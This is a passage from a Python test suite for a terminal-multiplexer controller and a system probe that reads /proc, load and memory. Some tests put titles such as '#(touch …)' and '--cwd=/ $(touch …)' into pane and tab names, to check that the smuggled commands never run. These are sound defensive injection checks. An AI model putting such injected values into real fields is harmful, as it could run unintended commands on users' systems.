        self.assertEqual(str(refused.exception), "cng-3:2 holds 2 panes in tmux; read one of them: %8@99, %9@99")


class Platform(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.proc = pathlib.Path(self.tmp.name)
        self.saved = (platform_probe.SYSTEM, platform_probe.PROC)
        platform_probe.SYSTEM, platform_probe.PROC = "Linux", str(self.proc)

    def tearDown(self):
        platform_probe.SYSTEM, platform_probe.PROC = self.saved
        self.tmp.cleanup()

    def test_linux_reads_working_folders_load_and_memory_from_proc(self):
        (self.proc / "123").mkdir()
        os.symlink("/srv/work/wt7", self.proc / "123" / "cwd")
        (self.proc / "456").mkdir()  # exited during the scan: no cwd link
        (self.proc / "self").mkdir()
        (self.proc / "loadavg").write_text("0.50 0.75 1.25 1/100 999\n")
        (self.proc / "meminfo").write_text("MemTotal:       16000000 kB\nMemFree: 1 kB\nMemAvailable:    4000000 kB\n")
        self.assertEqual(platform_probe.process_cwds(), (True, ["/srv/work/wt7"]))
        self.assertEqual(platform_probe.load_and_free(), (1.25, 25))
        self.assertEqual(platform_probe.total_memory_bytes(), 16000000 * 1024)

    def test_linux_skips_a_process_that_hides_its_folder(self):
        for pid, target in (("10", "/srv/work/wt7"), ("11", "/hidden")):
            (self.proc / pid).mkdir()
            os.symlink(target, self.proc / pid / "cwd")
        real = os.readlink

        def readlink(path, *a, **k):
            if str(path).endswith(os.path.join("11", "cwd")):
                raise PermissionError(13, "Permission denied")  # a non-dumpable process, such as ssh-agent
            return real(path, *a, **k)
        with mock.patch.object(platform_probe.os, "readlink", readlink):
            self.assertEqual(platform_probe.process_cwds(), (True, ["/srv/work/wt7"]))

    def test_linux_without_proc_cannot_vouch_for_a_scan(self):
        platform_probe.PROC = str(self.proc / "missing")
        self.assertEqual(platform_probe.process_cwds(), (False, []))
        self.assertIsNone(platform_probe.load_and_free())

    def test_macos_parses_sysctl_and_memory_pressure(self):
        platform_probe.SYSTEM = "Darwin"
        answers = {"sysctl": "{ 2.10 2.20 2.30 }\n", "memory_pressure": "System-wide memory free percentage: 61%\n"}
        with mock.patch.object(platform_probe.subprocess, "run",
                               lambda cmd, **k: SimpleNamespace(returncode=0, stdout=answers[cmd[0]], stderr="")):
            self.assertEqual(platform_probe.load_and_free(), (2.3, 61))

    def test_briefs_name_the_platforms_lock_command(self):
        self.assertEqual(platform_probe.lock_cmd("/tmp/a.lock", 3600), "flock -w 3600 /tmp/a.lock")
        platform_probe.SYSTEM = "Darwin"
        self.assertEqual(platform_probe.lock_cmd("/tmp/a.lock", 3600), "lockf -k -t 3600 /tmp/a.lock")

    def test_the_summary_names_the_system_and_the_disk(self):
        lines = platform_probe.summary(self.tmp.name)
        self.assertTrue(lines[0].startswith("system: Linux"))
        self.assertTrue(any(ln.startswith("disk free at") for ln in lines))


def live_probe(test, m, cwd):
    ok, lines = mux.probe(m, cwd)
    test.assertTrue(ok, "\n".join(lines))


@unittest.skipUnless(shutil.which("tmux"), "tmux is not installed")
class LiveTmux(unittest.TestCase):
    """On a private tmux server (its own socket), never the user's."""

    def setUp(self):
        self.sock = f"cng-test-{os.getpid()}-{self.id().rsplit('.', 1)[-1][:20]}"
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        # The socket lives in a folder removed after the test (a socket path must stay under about 104
        # bytes on macOS, so not in the long default temp folder).
        sockets = tempfile.TemporaryDirectory(prefix="cngt", dir="/tmp" if os.path.isdir("/tmp") else None)
        self.addCleanup(sockets.cleanup)
        env = mock.patch.dict(os.environ, {"TMUX_TMPDIR": sockets.name})
        env.start()
        self.addCleanup(env.stop)
        self.addCleanup(subprocess.run, ["tmux", "-L", self.sock, "kill-server"], capture_output=True)
        self.m = mux.Tmux(cfg={"tmux_socket": self.sock, "tmux_session": "cng-test"})

    def tmux(self, *args):
        return subprocess.run(["tmux", "-L", self.sock, *args], capture_output=True, text=True)

    def test_the_probe_passes_on_a_private_tmux_server(self):
        live_probe(self, self.m, self.tmp.name)

    def test_a_title_with_a_tmux_command_is_kept_as_text_and_never_runs(self):
        marker = pathlib.Path(self.tmp.name) / "ran"
        title = f"#7 Fix #(touch {marker})"
        ref, tid = self.m.create(title, "d", self.tmp.name)
        time.sleep(1)
        self.assertFalse(marker.exists())
        self.assertEqual(self.m.list()[tid]["name"], title)

    def test_a_server_without_the_runs_session_lists_nothing(self):
        self.tmux("new-session", "-d", "-s", "someone-else", "-c", self.tmp.name)
        self.assertEqual(self.m.list(), {})

    def test_an_id_from_before_a_server_restart_reaches_nothing(self):
        ref, old = self.m.create("one", "d", self.tmp.name)
        self.tmux("kill-server")
        ref, new = self.m.create("two", "d", self.tmp.name)  # a new server: the session and its ids start over
        self.assertEqual(old.split("@")[0], new.split("@")[0], "tmux numbers panes from the start again")
        self.assertNotEqual(old, new)
        self.assertFalse(self.m.reachable(old))
        with self.assertRaises(mux.MuxError):
            self.m.send_line(old, "echo should-not-arrive")
        self.assertIsNone(self.m.read(old, 5))
        self.assertFalse(self.m.close(old)[0])
        self.assertIn(new, self.m.list())


@unittest.skipUnless(shutil.which("herdr") and os.environ.get("CNG_LIVE_HERDR") == "1", "set CNG_LIVE_HERDR=1 with herdr installed")
class LiveHerdr(unittest.TestCase):
    def test_the_probe_passes_on_a_headless_herdr_session(self):
        sess = f"cngtest{os.getpid()}"
        server = subprocess.Popen(["herdr", "--session", sess, "server"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        def stop():
            subprocess.run(["herdr", "--session", sess, "server", "stop"], capture_output=True)
            server.wait(timeout=10)
            subprocess.run(["herdr", "session", "delete", sess], capture_output=True)
        self.addCleanup(stop)
        m = mux.Herdr(cfg={"herdr_session": sess})
        for _ in range(40):
            if m.available()[0]:
                break
            time.sleep(0.25)
        with tempfile.TemporaryDirectory() as d:
            live_probe(self, m, d)


@unittest.skipUnless(shutil.which("cmux") and os.environ.get("CNG_LIVE_CMUX") == "1", "set CNG_LIVE_CMUX=1 inside cmux")
class LiveCmux(unittest.TestCase):
    def test_the_probe_passes_in_cmux(self):
        with tempfile.TemporaryDirectory() as d:
            live_probe(self, mux.Cmux(), d)


@unittest.skipUnless(shutil.which("rex") and os.environ.get("CNG_LIVE_REX") == "1", "set CNG_LIVE_REX=1 with Rex running")
class LiveRex(unittest.TestCase):
    """In a session of its own, `cng-test-<pid>`, which the probe ends."""

    def setUp(self):
        self.m = mux.Rex(cfg={"rex_session": f"cng-test-{os.getpid()}"})
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)

    def test_the_probe_passes_in_rex(self):
        live_probe(self, self.m, self.tmp.name)

    def test_targets_are_tabs_of_one_session_and_titles_stay_text(self):
        marker = pathlib.Path(self.tmp.name) / "ran"
        tabs = []

        def tidy():
            for t in tabs:
                self.m.close(t)
            self.m.cleanup()
        self.addCleanup(tidy)
        for title in ("#7 Fix", f"--cwd=/ $(touch {marker})"):
            tabs.append(self.m.create(title, "d", self.tmp.name)[1])
        listed = self.m.list()
        self.assertEqual([listed[t]["name"] for t in tabs], ["#7 Fix", f"cwd=/ $(touch {marker})"])
        inspect = subprocess.run(["rex", "session", "inspect", self.m.run_session(), "--json"], capture_output=True, text=True)
        self.assertEqual(sorted(b["block_id"] for w in json.loads(inspect.stdout)["windows"]
                                for layer in w["layers"] for b in layer["blocks"]), sorted(tabs))
        self.assertFalse(marker.exists())


if __name__ == "__main__":
    unittest.main()
